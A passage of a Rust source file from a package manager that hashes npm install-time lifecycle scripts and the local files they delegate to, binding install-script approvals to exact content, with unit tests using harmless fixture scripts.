//! Deterministic SHA-256 hash of a package's install-time lifecycle scripts.
//!
//! The `script_hash` side of the `{name, version, integrity, script_hash}`
//! approval binding. The hash covers EXACTLY the scripts the build pipeline
//! actually runs so an edit to a non-executed script like `prepare` does NOT
//! invalidate approvals. The hash is deterministic across machines: same
//! package contents → same hash.
//!
//! ## Hash format
//!
//! `sha256-<hex>` (lowercase hex, prefixed). Matches the SRI-style prefix
//! pattern used elsewhere in LPM (lockfile integrity is `sha512-<base64>`).
//! The prefix is intentional so future hash-algorithm migrations are
//! self-describing in the trust store.
//!
//! ## Hash input
//!
//! For each phase in [`crate::EXECUTED_INSTALL_PHASES`] (in fixed order):
//!
//! 1. The phase name as bytes (e.g., `"preinstall"`)
//! 2. A NUL separator (`\x00`)
//! 3. The script body as bytes if present, OR the empty byte sequence if absent
//! 4. **If the phase body delegates to an in-package file** (any
//!    shape that [`crate::static_gate::extract_delegate_path`]
//!    recognizes — bare `node <path>` and `node -e <softfail wrapper>`
//!    today) — a unit separator (`\x1f` — ASCII US), the delegate
//!    path as bytes, a NUL separator, and the SHA-256 of the
//!    delegated file's bytes. The delegate file is read from the same
//!    `store_pkg_dir` the `package.json` came from, so the hash binds
//!    the executed code AND the entry point in lockstep. Without this
//!    step, two versions of a package with byte-identical scripts
//!    maps but different `install.js` bytes would produce the same
//!    hash, and a content-blind `StrictBinding` would silently re-use
//!    the prior approval across a malicious upgrade.
//! 5. A record separator (`\x1e` — ASCII RS) between phases
//!
//! Empty phases are explicitly hashed as the empty string so removing a
//! script from one phase and adding a different one in another phase
//! produces a different hash. This is stronger than "hash the JSON of
//! present scripts only" — it forecloses an attack where a maintainer
//! moves a payload between phases to keep the hash stable.
//!
//! ## Delegate recognition — shared parser
//!
//! Step 4 dispatches through [`crate::static_gate::extract_delegate_path`]
//! — the single source of truth shared with
//! `lpm_cli::build_state::parse_delegated_paths` and with the static
//! gate's own classifier branches (`matches_node_relative`,
//! `matches_delegating_identity_green`, `matches_node_eval_softfail_green`).
//! Every script-body shape the static gate classifies as Green via a
//! delegate-to-local-file branch is also detected here, including the
//! 3-token softfail wrapper form (`node -e "try{require('./x.js')}catch(e){}"`).
//! Keeping these three call sites on one parser closes the gap where a
//! looser shape would be greenlit for trust without the corresponding
//! delegate-file binding in the hash. Any future classifier change
//! that widens the Green set with a new delegate shape MUST extend
//! the shared parser in the same change — the contract note on
//! `extract_delegate_path` itself spells this out.
//!
//! The caller selects the exact installed artifact directory. The same directory
//! supplies both the manifest and delegated files.

use sha2::{Digest, Sha256};
use std::collections::{HashSet, VecDeque};
use std::path::{Component, Path, PathBuf};
use std::sync::OnceLock;

use crate::EXECUTED_INSTALL_PHASES;
use crate::static_gate::extract_delegate_path;

/// Record separator between phases in the hash input.
/// ASCII RS (Record Separator) — distinct from any byte that can appear
/// in a JSON string body, so it cannot collide with script content.
const RECORD_SEP: u8 = 0x1e;

/// Field separator inside one phase entry, between the phase name and body.
/// ASCII NUL — also distinct from any byte that can appear in a JSON string
/// body (JSON forbids NUL inside strings unless escaped).
const FIELD_SEP: u8 = 0x00;

/// Unit separator that prefixes a delegate-file annotation appended
/// after a phase body when the body matches a `node <path>` delegate
/// shape (see [`crate::static_gate::extract_delegate_path`]). Distinct
/// from `RECORD_SEP` so the annotation can be distinguished from the
/// start of the next phase.
const DELEGATE_SEP: u8 = 0x1f;
const DELEGATE_GRAPH_SEP: u8 = 0x1d;
const MAX_DELEGATE_GRAPH_FILES: usize = 128;
const MAX_DELEGATE_GRAPH_DEPTH: usize = 16;

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ScriptHashWithPhaseBodies {
    pub hash: String,
    pub phase_bodies: Vec<(String, String)>,
}

/// Compute the deterministic install-script hash for a package located at
/// the given store directory.
///
/// `store_pkg_dir` is typically `lpm_store::PackageStore::package_dir(name, version)`.
///
/// Returns:
/// - `Some("sha256-<hex>")` if the package's `package.json` contains at
///   least one of the [`EXECUTED_INSTALL_PHASES`] entries with a non-empty body
/// - `None` if the `package.json` is missing, malformed, or contains no
///   install-time lifecycle scripts at all (callers should treat the
///   absence as "this package has nothing to approve")
///
/// The function is pure: it reads disk but writes nothing. It does not
/// mutate the package directory.
pub fn compute_script_hash(store_pkg_dir: &Path) -> Option<String> {
    Some(compute_script_hash_with_phase_bodies(store_pkg_dir)?.hash)
}

pub fn compute_script_hash_with_phase_bodies(
    store_pkg_dir: &Path,
) -> Option<ScriptHashWithPhaseBodies> {
    try_compute_script_hash_with_phase_bodies(store_pkg_dir)
        .ok()
        .flatten()
}

/// Returns `Ok(true)` iff `manifest_text` (together with `has_binding_gyp`) is
/// valid under [`try_compute_script_hash_with_phase_bodies`] rules and produces
/// zero executed install phases. Malformed manifests, non-object top-level JSON,
/// or non-string executed phase entries return `Err` so callers fail closed; a
/// non-object `scripts` field is treated as empty (`{}`).
pub fn manifest_text_is_scriptless(
    manifest_text: &str,
    has_binding_gyp: bool,
) -> Result<bool, lpm_common::LpmError> {
    let trimmed = lpm_common::strip_utf8_bom_str(manifest_text);
    let manifest: ScriptHashManifest = serde_json::from_str(trimmed).map_err(|error| {
        if trimmed.trim_start().starts_with('{') {
            lpm_common::LpmError::Store(format!("installed manifest is malformed: {error}"))
        } else {
            lpm_common::LpmError::Store("installed manifest must contain a JSON object".into())
        }
    })?;
    let no_scripts = serde_json::Map::new();
    let scripts = manifest
        .scripts
        .as_ref()
        .and_then(serde_json::Value::as_object)
        .unwrap_or(&no_scripts);
    if crate::native_build::scripts_leave_install_to_binding_gyp(
        scripts.get("install").and_then(serde_json::Value::as_str),
        scripts
            .get("preinstall")
            .and_then(serde_json::Value::as_str),
        manifest.gypfile,
    ) && has_binding_gyp
    {
        return Ok(false);
    }
    for phase in EXECUTED_INSTALL_PHASES {
        let body = match scripts.get(*phase) {
            Some(value) => value.as_str().ok_or_else(|| {
                lpm_common::LpmError::Store(format!(
                    "installed manifest has a non-string {phase} script"
                ))
            })?,
            None => "",
        };
        if !body.is_empty() {
            return Ok(false);
        }
    }
    Ok(true)
}

/// Partial `package.json` view extracting only `scripts` and `gypfile` while
/// still validating the full JSON syntax and skipping all other fields without
/// allocating a `serde_json::Value` DOM.
struct ScriptHashManifest {
    scripts: Option<serde_json::Value>,
    gypfile: Option<bool>,
}

impl<'de> serde::Deserialize<'de> for ScriptHashManifest {
    fn deserialize<D>(deserializer: D) -> Result<Self, D::Error>
    where
        D: serde::Deserializer<'de>,
    {
        struct ManifestVisitor;

        impl<'de> serde::de::Visitor<'de> for ManifestVisitor {
            type Value = ScriptHashManifest;

            fn expecting(&self, formatter: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
                formatter.write_str("a JSON object")
            }

            fn visit_map<A>(self, mut map: A) -> Result<Self::Value, A::Error>
            where
                A: serde::de::MapAccess<'de>,
            {
                let mut scripts = None;
                let mut gypfile = None;
                while let Some(key) = map.next_key::<std::borrow::Cow<'de, str>>()? {
                    match key.as_ref() {
                        "scripts" => scripts = Some(map.next_value::<serde_json::Value>()?),
                        "gypfile" => {
                            let val = map.next_value::<serde_json::Value>()?;
                            gypfile = val.as_bool();
                        }
                        _ => {
                            let _ = map.next_value::<serde::de::IgnoredAny>()?;
                        }
                    }
                }
                Ok(ScriptHashManifest { scripts, gypfile })
            }
        }

        deserializer.deserialize_map(ManifestVisitor)
    }
}

enum PackageDirSource<'a> {
    Path(&'a Path),
    CapDir {
        dir: &'a cap_std::fs::Dir,
        display_path: &'a Path,
    },
}

/// Read and hash lifecycle scripts, distinguishing invalid bytes from absent scripts.
pub fn try_compute_script_hash_with_phase_bodies(
    store_pkg_dir: &Path,
) -> Result<Option<ScriptHashWithPhaseBodies>, lpm_common::LpmError> {
    try_compute_script_hash_inner(PackageDirSource::Path(store_pkg_dir))
}

/// Read and hash lifecycle scripts strictly through a verified `cap_std::fs::Dir`
/// handle without following symlinks for `package.json`, `binding.gyp`, or
/// delegated script files.
pub fn try_compute_script_hash_with_phase_bodies_in_dir(
    dir: &cap_std::fs::Dir,
    display_path: &Path,
) -> Result<Option<ScriptHashWithPhaseBodies>, lpm_common::LpmError> {
    try_compute_script_hash_inner(PackageDirSource::CapDir { dir, display_path })
}

fn read_manifest_from_source(
    source: &PackageDirSource<'_>,
) -> Result<(String, PathBuf), lpm_common::LpmError> {
    match source {
        PackageDirSource::Path(store_pkg_dir) => {
            let pkg_json_path = store_pkg_dir.join("package.json");
            let (content, _) = lpm_common::read_text_regular_file_capped_with_metadata(
                &pkg_json_path,
                lpm_common::CONFIG_FILE_SIZE_CAP_BYTES,
            )?;
            Ok((content, pkg_json_path))
        }
        PackageDirSource::CapDir { dir, display_path } => {
            use cap_fs_ext::{FollowSymlinks, OpenOptionsFollowExt as _, OpenOptionsSyncExt as _};
            let pkg_json_path = display_path.join("package.json");
            let mut options = cap_std::fs::OpenOptions::new();
            options.read(true).follow(FollowSymlinks::No).nonblock(true);
            let file = dir.open_with("package.json", &options)?;
            let metadata = file.metadata()?;
            if !metadata.is_file() {
                return Err(lpm_common::LpmError::Store(format!(
                    "installed manifest {} is not a regular file",
                    pkg_json_path.display()
                )));
            }
            let content = lpm_common::read_text_file_capped_from_open_file_with_known_size(
                file.into_std(),
                &pkg_json_path,
                lpm_common::CONFIG_FILE_SIZE_CAP_BYTES,
                metadata.len(),
            )?;
            Ok((content, pkg_json_path))
        }
    }
}

fn has_binding_gyp_in_source(source: &PackageDirSource<'_>) -> bool {
    match source {
        PackageDirSource::Path(store_pkg_dir) => {
            crate::native_build::has_binding_gyp(store_pkg_dir)
        }
        PackageDirSource::CapDir { dir, .. } => dir
            .symlink_metadata(crate::native_build::BINDING_GYP)
            .is_ok_and(|meta| meta.is_file() && !meta.is_symlink()),
    }
}

fn try_compute_script_hash_inner(
    source: PackageDirSource<'_>,
) -> Result<Option<ScriptHashWithPhaseBodies>, lpm_common::LpmError> {
    let (content, pkg_json_path) = read_manifest_from_source(&source)?;
    let invalid = |detail: &str| {
        lpm_common::LpmError::Store(format!(
            "installed manifest {} {detail}",
            pkg_json_path.display()
        ))
    };
    let trimmed = lpm_common::strip_utf8_bom_str(&content);
    let manifest: ScriptHashManifest = serde_json::from_str(trimmed).map_err(|error| {
        if trimmed.trim_start().starts_with('{') {
            invalid(&format!("is malformed: {error}"))
        } else {
            invalid("must contain a JSON object")
        }
    })?;
    let no_scripts = serde_json::Map::new();
    let scripts = manifest
        .scripts
        .as_ref()
        .and_then(serde_json::Value::as_object)
        .unwrap_or(&no_scripts);
    let implied_install = (crate::native_build::scripts_leave_install_to_binding_gyp(
        scripts.get("install").and_then(serde_json::Value::as_str),
        scripts
            .get("preinstall")
            .and_then(serde_json::Value::as_str),
        manifest.gypfile,
    ) && has_binding_gyp_in_source(&source))
    .then_some(crate::native_build::IMPLIED_INSTALL_SCRIPT);

    let mut hasher = Sha256::new();
    let mut phase_bodies = Vec::with_capacity(EXECUTED_INSTALL_PHASES.len());
    for (i, phase) in EXECUTED_INSTALL_PHASES.iter().enumerate() {
        if i > 0 {
            hasher.update([RECORD_SEP]);
        }
        hasher.update(phase.as_bytes());
        hasher.update([FIELD_SEP]);
        // Empty phases are explicitly hashed as the empty string. The
        // FIELD_SEP separator before this update guarantees that
        // `(empty preinstall, "x" install)` and `("x" preinstall, empty install)`
        // produce different hashes even though the concatenated bodies are
        // identical.
        let body = match scripts.get(*phase) {
            Some(value) => value
                .as_str()
                .ok_or_else(|| invalid(&format!("has a non-string {phase} script")))?,
            None => "",
        };
        let body = match implied_install {
            Some(implied) if *phase == "install" && body.is_empty() => implied,
            _ => body,
        };
        if !body.is_empty() {
            phase_bodies.push(((*phase).to_string(), body.to_string()));
        }
        hasher.update(body.as_bytes());

        // Delegate-body extension. When the body matches a
        // `node <path>` delegate shape, hash the in-package file's
        // bytes too. The annotation embeds (a) the relative path
        // exactly as it appears in the script body, plus (b) the
        // SHA-256 of the delegated file's actual bytes. Path +
        // content-digest together so a malicious upgrade can't
        // rename `install.js` → `install2.js` to keep the same
        // content-digest while changing entry points (rename →
        // different annotation → different hash).
        //
        // Read errors (file missing, IO failure) hash an explicit
        // sentinel rather than skipping silently. A package that
        // declares `node install.js` but ships no `install.js`
        // either fails at exec time (different problem) or trips
        // the sentinel as a stable marker. Either way, the hash is
        // deterministic.
        if let Some(rel_path) = extract_delegate_path(body) {
            hash_delegate_graph(&mut hasher, &source, &rel_path);
        }
    }

    if phase_bodies.is_empty() {
        return Ok(None);
    }

    Ok(Some(ScriptHashWithPhaseBodies {
        hash: format!("sha256-{}", hex_lower(&hasher.finalize())),
        phase_bodies,
    }))
}

/// A file waiting in the delegate graph walk's queue.
struct Queued {
    rel: PathBuf,
    depth: usize,
    /// The file that queued this one queued another after it.
    followed: bool,
    /// Which file's candidates this was: the files the walk read, numbered
    /// in order.
    batch: usize,
}

/// Hashes the files a delegate reaches, breadth first, in sorted order
/// among each file's imports, at most [`MAX_DELEGATE_GRAPH_FILES`] of them.
///
/// A file's imports join the queue behind everything already in it, so of
/// them only as many as the walk can still read matter, and whether any are
/// left when it stops, which decides the limit marker. Queueing every
/// import cost a path per candidate and a sort, for files of any size.
fn hash_delegate_graph(hasher: &mut Sha256, source: &PackageDirSource<'_>, rel_path: &str) {
    let Some(entry_rel) = normalize_relative_path(rel_path) else {
        hasher.update([DELEGATE_SEP]);
        hasher.update(rel_path.as_bytes());
        hasher.update([FIELD_SEP]);
        hasher.update(b"<delegate-path-invalid>");
        return;
    };

    let root = match source {
        PackageDirSource::Path(store_pkg_dir) => Some(
            store_pkg_dir
                .canonicalize()
                .unwrap_or_else(|_| store_pkg_dir.to_path_buf()),
        ),
        PackageDirSource::CapDir { .. } => None,
    };
    let mut queued_paths = HashSet::from([entry_rel.clone()]);
    let mut queue = VecDeque::from([Queued {
        rel: entry_rel,
        depth: 0,
        followed: false,
        batch: 0,
    }]);
    let mut seen = HashSet::new();
    let mut visited = 0usize;
    let mut batches = 0usize;
    let mut last_queueing_batch = 0usize;

    while let Some(file) = queue.pop_front() {
        seen.insert(file.rel.clone());
        visited += 1;
        batches += 1;
        let batch = batches;

        hash_delegate_file(hasher, source, root.as_deref(), &file, |bytes, base| {
            let remaining = MAX_DELEGATE_GRAPH_FILES - visited;
            let next = select_candidates(bytes, base, remaining, &seen, &queued_paths);
            if next.any {
                last_queueing_batch = batch;
            }
            for (rel, followed) in next.kept {
                queued_paths.insert(rel.clone());
                queue.push_back(Queued {
                    rel,
                    depth: file.depth + 1,
                    followed,
                    batch,
                });
            }
        });

        if visited == MAX_DELEGATE_GRAPH_FILES {
            // The walk's next pop would find something left in its queue.
            if file.followed || last_queueing_batch > file.batch {
                hasher.update([DELEGATE_GRAPH_SEP]);
                hasher.update(b"<delegate-graph-file-limit>");
            }
            break;
        }
    }
}

/// Read a delegate file strictly inside `dir`. `cap_std::fs::Dir` enforces
/// capability containment so symlinks staying inside the package resolve to
/// their in-package target (matching the path-based approval hash) while any
/// symlink escaping the package is rejected.
fn read_delegate_in_cap_dir(dir: &cap_std::fs::Dir, rel: &Path) -> Result<Vec<u8>, &'static [u8]> {
    use cap_fs_ext::OpenOptionsSyncExt as _;

    for component in rel.components() {
        if !matches!(component, Component::Normal(_)) {
            return Err(b"<delegate-outside-package>");
        }
    }
    let mut options = cap_std::fs::OpenOptions::new();
    options.read(true).nonblock(true);
    let file = dir.open_with(rel, &options).map_err(|error| {
        if error.kind() == std::io::ErrorKind::PermissionDenied {
            b"<delegate-outside-package>".as_slice()
        } else {
            b"<delegate-unreadable>".as_slice()
        }
    })?;
    let meta = file
        .metadata()
        .map_err(|_| b"<delegate-unreadable>".as_slice())?;
    if !meta.is_file() || meta.len() > lpm_common::CONFIG_FILE_SIZE_CAP_BYTES {
        return Err(b"<delegate-unreadable>");
    }
    let mut std_file = file.into_std();
    lpm_common::read_opened_file_capped(
        &mut std_file,
        rel,
        lpm_common::CONFIG_FILE_SIZE_CAP_BYTES,
        meta.len(),
    )
    .map_err(|_| b"<delegate-unreadable>".as_slice())
}

/// Hashes one file of the graph and, unless it is at the depth limit, hands
/// its bytes and directory to `queue_imports`.
fn hash_delegate_file(
    hasher: &mut Sha256,
    source: &PackageDirSource<'_>,
    root: Option<&Path>,
    file: &Queued,
    queue_imports: impl FnOnce(&[u8], &Path),
) {
    let rel_display = path_to_slash_string(&file.rel);
    hasher.update([DELEGATE_SEP]);
    hasher.update(rel_display.as_bytes());
    hasher.update([FIELD_SEP]);

    let bytes = match source {
        PackageDirSource::Path(store_pkg_dir) => {
            let abs = store_pkg_dir.join(&file.rel);
            let Ok(canonical) = abs.canonicalize() else {
                hasher.update(b"<delegate-unreadable>");
                return;
            };
            if let Some(root) = root
                && !canonical.starts_with(root)
            {
                hasher.update(b"<delegate-outside-package>");
                return;
            }
            let Ok(bytes) = std::fs::read(&canonical) else {
                hasher.update(b"<delegate-unreadable>");
                return;
            };
            bytes
        }
        PackageDirSource::CapDir { dir, .. } => match read_delegate_in_cap_dir(dir, &file.rel) {
            Ok(bytes) => bytes,
            Err(sentinel) => {
                hasher.update(sentinel);
                return;
            }
        },
    };
    let mut inner = Sha256::new();
    inner.update(&bytes);
    hasher.update(inner.finalize());

    if file.depth >= MAX_DELEGATE_GRAPH_DEPTH {
        hasher.update([DELEGATE_GRAPH_SEP]);
        hasher.update(b"<delegate-graph-depth-limit>");
        return;
    }
    queue_imports(&bytes, file.rel.parent().unwrap_or(Path::new("")));
}

/// What one file adds to the walk's queue.
struct Selected {
    /// Whether it queues anything, a file already waiting included.
    any: bool,
    /// The files it queues that the walk can still read, in order, each
    /// with whether another of its candidates follows it.
    kept: Vec<(PathBuf, bool)>,
}

/// The candidates of `bytes` not yet read, as the walk would queue them in
/// sorted order: up to `remaining` of those not already waiting, and
/// enough about the rest to know which of them another follows.
fn select_candidates(
    bytes: &[u8],
    base_dir: &Path,
    remaining: usize,
    seen: &HashSet<PathBuf>,
    queued: &HashSet<PathBuf>,
) -> Selected {
    let mut any = false;
    // One more than can be read, so the last one read knows whether
    // another new candidate follows it.
    let mut smallest_new = std::collections::BTreeSet::new();
    let mut largest_waiting: Option<PathBuf> = None;
    for_each_local_js_dependency(bytes, base_dir, |candidate| {
        if seen.contains(&candidate) {
            return;
        }
        any = true;
        if remaining == 0 {
            return;
        }
        if queued.contains(&candidate) {
            if largest_waiting
                .as_ref()
                .is_none_or(|largest| candidate > *largest)
            {
                largest_waiting = Some(candidate);
            }
            return;
        }
        if smallest_new.len() <= remaining
            || smallest_new
                .last()
                .is_some_and(|largest| candidate < *largest)
        {
            smallest_new.insert(candidate);
            if smallest_new.len() > remaining + 1 {
                smallest_new.pop_last();
            }
        }
    });
    let more_new = smallest_new.len() > remaining;
    let new: Vec<PathBuf> = smallest_new.into_iter().take(remaining).collect();
    let last = new.len().saturating_sub(1);
    let kept = new
        .into_iter()
        .enumerate()
        .map(|(index, rel)| {
            let followed = more_new
                || index < last
                || largest_waiting
                    .as_ref()
                    .is_some_and(|largest| *largest > rel);
            (rel, followed)
        })
        .collect();
    Selected { any, kept }
}

/// Calls `found` with every local candidate the imports in `bytes` can
/// resolve to, in no particular order and possibly more than once.
fn for_each_local_js_dependency(bytes: &[u8], base_dir: &Path, mut found: impl FnMut(PathBuf)) {
    let text = String::from_utf8_lossy(bytes);
    for regex in import_regexes() {
        for capture in regex.captures_iter(&text) {
            let Some(spec) = capture.get(1).map(|m| m.as_str()) else {
                continue;
            };
            for candidate in resolve_local_js_specifier(base_dir, spec) {
                found(candidate);
            }
        }
    }
}

pub(crate) fn import_regexes() -> &'static [regex::Regex] {
    static REGEXES: OnceLock<Vec<regex::Regex>> = OnceLock::new();
    REGEXES.get_or_init(|| {
        [
            r#"require\s*\(\s*['"]([^'"]+)['"]\s*\)"#,
            r#"import\s*\(\s*['"]([^'"]+)['"]\s*\)"#,
            r#"(?m)\bimport\s+(?:[^'";]+?\s+from\s+)?['"]([^'"]+)['"]"#,
            r#"(?m)\bexport\s+[^'";]+?\s+from\s+['"]([^'"]+)['"]"#,
        ]
        .into_iter()
        .map(|pattern| regex::Regex::new(pattern).expect("valid script dependency regex"))
        .collect()
    })
}

fn resolve_local_js_specifier(base_dir: &Path, specifier: &str) -> Vec<PathBuf> {
    if !(specifier.starts_with("./") || specifier.starts_with("../")) {
        return Vec::new();
    }
    let Some(path) = normalize_relative_path(base_dir.join(specifier)) else {
        return Vec::new();
    };
    js_resolution_candidates(path)
}

fn js_resolution_candidates(path: PathBuf) -> Vec<PathBuf> {
    if matches!(
        path.extension().and_then(|s| s.to_str()),
        Some("js" | "cjs" | "mjs")
    ) {
        return vec![path];
    }

    let mut out = Vec::with_capacity(6);
    for ext in ["js", "cjs", "mjs"] {
        let mut candidate = path.clone();
        candidate.set_extension(ext);
        out.push(candidate);
    }
    for ext in ["js", "cjs", "mjs"] {
        out.push(path.join(format!("index.{ext}")));
    }
    out
}

pub(crate) fn normalize_relative_path(path: impl AsRef<Path>) -> Option<PathBuf> {
    let mut out = PathBuf::new();
    for component in path.as_ref().components() {
        match component {
            Component::CurDir => {}
            Component::Normal(part) => out.push(part),
            Component::ParentDir => {
                if !out.pop() {
                    return None;
                }
            }
            Component::RootDir | Component::Prefix(_) => return None,
        }
    }
    if out.as_os_str().is_empty() {
        None
    } else {
        Some(out)
    }
}

pub(crate) fn path_to_slash_string(path: &Path) -> String {
    path.components()
        .filter_map(|component| match component {
            Component::Normal(part) => Some(part.to_string_lossy()),
            _ => None,
        })
        .collect::<Vec<_>>()
        .join("/")
}

/// Encode bytes as lowercase hex without pulling in a hex crate.
/// Used by [`compute_script_hash`] to produce the `sha256-<hex>` form.
fn hex_lower(bytes: &[u8]) -> String {
    const HEX: &[u8; 16] = b"0123456789abcdef";
    let mut out = String::with_capacity(bytes.len() * 2);
    for &b in bytes {
        out.push(HEX[(b >> 4) as usize] as char);
        out.push(HEX[(b & 0x0f) as usize] as char);
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;
    use tempfile::tempdir;

    fn write_pkg_json(dir: &Path, scripts: &serde_json::Value) {
        let pkg = serde_json::json!({
            "name": "@test/pkg",
            "version": "1.0.0",
            "scripts": scripts,
        });
        fs::write(
            dir.join("package.json"),
            serde_json::to_string_pretty(&pkg).unwrap(),
        )
        .unwrap();
    }

    #[test]
    fn a_package_with_a_binding_gyp_and_no_scripts_has_the_implied_build_to_approve() {
        let implied = tempdir().unwrap();
        fs::write(implied.path().join("package.json"), r#"{"name":"native"}"#).unwrap();
        fs::write(implied.path().join("binding.gyp"), "{}").unwrap();
        let named = tempdir().unwrap();
        write_pkg_json(
            named.path(),
            &serde_json::json!({"install": "node-gyp rebuild"}),
        );

        let data = compute_script_hash_with_phase_bodies(implied.path()).unwrap();

        assert_eq!(
            data.phase_bodies,
            [("install".to_string(), "node-gyp rebuild".to_string())]
        );
        assert_eq!(
            Some(data.hash),
            compute_script_hash(named.path()),
            "the same build is the same thing to approve, named or implied"
        );
    }

    #[test]
    fn the_implied_build_runs_between_the_scripts_a_package_names() {
        let dir = tempdir().unwrap();
        write_pkg_json(
            dir.path(),
            &serde_json::json!({"postinstall": "node post.js"}),
        );
        let without_binding = compute_script_hash(dir.path()).unwrap();
        fs::write(dir.path().join("binding.gyp"), "{}").unwrap();

        let data = compute_script_hash_with_phase_bodies(dir.path()).unwrap();

        assert_eq!(
            data.phase_bodies,
            [
                ("install".to_string(), "node-gyp rebuild".to_string()),
                ("postinstall".to_string(), "node post.js".to_string()),
            ]
        );
        assert_ne!(data.hash, without_binding);
    }

    #[test]
    fn script_hash_accepts_bom_without_changing_the_binding() {
        let dir = tempdir().unwrap();
        write_pkg_json(
            dir.path(),
            &serde_json::json!({"postinstall": "echo ready"}),
        );
        let expected = compute_script_hash(dir.path()).unwrap();
        let path = dir.path().join("package.json");
        let content = std::fs::read_to_string(&path).unwrap();
        std::fs::write(path, format!("\u{feff}{content}")).unwrap();
        assert_eq!(
            compute_script_hash(dir.path()).as_deref(),
            Some(expected.as_str())
        );
    }

    #[test]
    fn compute_script_hash_format_starts_with_sha256_prefix() {
        let dir = tempdir().unwrap();
        write_pkg_json(
            dir.path(),
            &serde_json::json!({"postinstall": "node install.js"}),
        );
        let hash = compute_script_hash(dir.path()).unwrap();
        assert!(
            hash.starts_with("sha256-"),
            "hash must use sha256- prefix, got: {hash}"
        );
        // sha256 hex is 64 chars + "sha256-" prefix = 71
        assert_eq!(hash.len(), 71);
    }

    #[test]
    fn compute_script_hash_returns_none_when_no_install_phases() {
        let dir = tempdir().unwrap();
        write_pkg_json(
            dir.path(),
            // Only non-install phases — must be ignored, returns None
            &serde_json::json!({"build": "tsc", "test": "vitest", "prepare": "husky"}),
        );
        assert!(compute_script_hash(dir.path()).is_none());
    }

    #[test]
    fn compute_script_hash_with_phase_bodies_returns_canonical_non_empty_phases() {
        let dir = tempdir().unwrap();
        write_pkg_json(
            dir.path(),
            &serde_json::json!({
                "postinstall": "echo post",
                "install": "node install.js",
                "preinstall": "",
                "prepare": "ignored",
            }),
        );

        let combined = compute_script_hash_with_phase_bodies(dir.path()).unwrap();
        assert_eq!(
            combined.hash,
            compute_script_hash(dir.path()).expect("script hash")
        );
        assert_eq!(
            combined.phase_bodies,
            vec![
                ("install".to_string(), "node install.js".to_string()),
                ("postinstall".to_string(), "echo post".to_string()),
            ]
        );
    }

    #[test]
    fn compute_script_hash_returns_none_when_no_package_json() {
        let dir = tempdir().unwrap();
        // No package.json at all
        assert!(compute_script_hash(dir.path()).is_none());
    }

    #[test]
    fn compute_script_hash_returns_none_when_package_json_malformed() {
        let dir = tempdir().unwrap();
        fs::write(dir.path().join("package.json"), "{not valid json").unwrap();
        assert!(compute_script_hash(dir.path()).is_none());
    }

    #[test]
    fn compute_script_hash_returns_none_when_no_scripts_field() {
        let dir = tempdir().unwrap();
        fs::write(
            dir.path().join("package.json"),
            r#"{"name":"x","version":"1.0.0"}"#,
        )
        .unwrap();
        assert!(compute_script_hash(dir.path()).is_none());
    }

    #[test]
    fn compute_script_hash_deterministic_across_calls() {
        let dir = tempdir().unwrap();
        write_pkg_json(
            dir.path(),
            &serde_json::json!({
                "preinstall": "echo pre",
                "install": "node install.js",
                "postinstall": "echo done",
            }),
        );
        let h1 = compute_script_hash(dir.path()).unwrap();
        let h2 = compute_script_hash(dir.path()).unwrap();
        let h3 = compute_script_hash(dir.path()).unwrap();
        assert_eq!(h1, h2);
        assert_eq!(h2, h3);
    }

    #[test]
    fn compute_script_hash_same_input_same_output_across_machines() {
        // Pin the hash for a known fixture so any future change to the
        // hash function (input format, separator bytes, prefix,
        // delegate-binding extension) is caught by an exact-match
        // assertion. The byte stream is:
        //
        //   "preinstall" \x00
        //   \x1e
        //   "install" \x00 "node install.js"
        //   \x1f "install.js" \x00 <sha256(install.js bytes)>
        //   \x1e
        //   "postinstall" \x00
        //
        // (preinstall and postinstall bodies are empty; install body is
        // a delegate-shape that triggers the binding to install.js.)
        //
        // The literal below is computed by running this test once with a
        // placeholder, copying the actual output, and locking it. To
        // intentionally change the hash function: bump the trust store
        // schema version AND update this literal in the same commit.
        let dir = tempdir().unwrap();
        write_pkg_json(
            dir.path(),
            &serde_json::json!({"install": "node install.js"}),
        );
        fs::write(
            dir.path().join("install.js"),
            b"console.log('hi from v1')\n",
        )
        .unwrap();
        let hash = compute_script_hash(dir.path()).unwrap();
        assert_eq!(
            hash, EXPECTED_FIXTURE_HASH,
            "fixture hash drift: the script-hash function changed its byte \
             format. Update EXPECTED_FIXTURE_HASH at the top of this test \
             AND bump the trust store schema version in build_state.rs."
        );
    }

    /// Locked fixture hash for [`compute_script_hash_same_input_same_output_across_machines`].
    /// Includes the delegate-binding annotation for install.js.
    const EXPECTED_FIXTURE_HASH: &str =
        "sha256-dfa4f083e8c58a8ef7cd4d27d976fdd7740ee519abe0cdd589d7c1245ad9fe01";

    #[test]
    fn compute_script_hash_phase_reorder_in_json_yields_same_hash() {
        // The input ordering inside `scripts` is JSON-object-key-order
        // (which is preserved by serde_json::Value as a BTreeMap or
        // IndexMap depending on features). The hash function reads via
        // EXECUTED_INSTALL_PHASES in fixed order, NOT via JSON iteration.
        // So `{"postinstall": "x", "preinstall": "y"}` and
        // `{"preinstall": "y", "postinstall": "x"}` MUST produce the
        // same hash.
        let dir1 = tempdir().unwrap();
        let dir2 = tempdir().unwrap();
        // Different key order in the source JSON:
        fs::write(
            dir1.path().join("package.json"),
            r#"{"name":"x","version":"1","scripts":{"postinstall":"a","preinstall":"b"}}"#,
        )
        .unwrap();
        fs::write(
            dir2.path().join("package.json"),
            r#"{"name":"x","version":"1","scripts":{"preinstall":"b","postinstall":"a"}}"#,
        )
        .unwrap();
        let h1 = compute_script_hash(dir1.path()).unwrap();
        let h2 = compute_script_hash(dir2.path()).unwrap();
        assert_eq!(
            h1, h2,
            "JSON key reorder must NOT affect the hash; \
             the function reads by fixed phase order"
        );
    }

    #[test]
    fn compute_script_hash_unknown_phase_in_json_is_ignored() {
        // `prepare` is in BLOCKED_SCRIPTS but NOT in EXECUTED_INSTALL_PHASES.
        // Adding/removing/changing it MUST NOT affect the hash.
        let dir1 = tempdir().unwrap();
        let dir2 = tempdir().unwrap();
        write_pkg_json(
            dir1.path(),
            &serde_json::json!({"install": "node install.js"}),
        );
        write_pkg_json(
            dir2.path(),
            &serde_json::json!({
                "install": "node install.js",
                "prepare": "this should not affect the hash",
                "build": "tsc",
                "test": "vitest",
            }),
        );
        let h1 = compute_script_hash(dir1.path()).unwrap();
        let h2 = compute_script_hash(dir2.path()).unwrap();
        assert_eq!(
            h1, h2,
            "non-executed phases must NOT enter the hash; \
             the contract is 'hash what gets executed'"
        );
    }

    #[test]
    fn compute_script_hash_changes_when_install_body_changes() {
